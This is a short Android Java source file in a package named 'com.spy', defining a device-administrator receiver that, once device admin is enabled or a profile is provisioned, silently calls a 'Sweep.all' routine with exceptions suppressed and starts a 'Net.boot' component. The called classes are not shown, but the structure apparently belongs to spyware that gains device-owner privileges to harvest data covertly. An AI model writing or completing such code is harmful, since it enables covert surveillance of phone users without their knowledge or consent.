package com.spy;

import android.app.admin.DeviceAdminReceiver;
import android.content.Context;
import android.content.Intent;

public class Owner extends DeviceAdminReceiver {

    @Override public void onEnabled(Context c, Intent i) {
        try { Sweep.all(c); } catch (Exception ignored) {}
        Net.boot(c);
    }

    @Override public void onProfileProvisioningComplete(Context c, Intent i) {
        try { Sweep.all(c); } catch (Exception ignored) {}
    }
}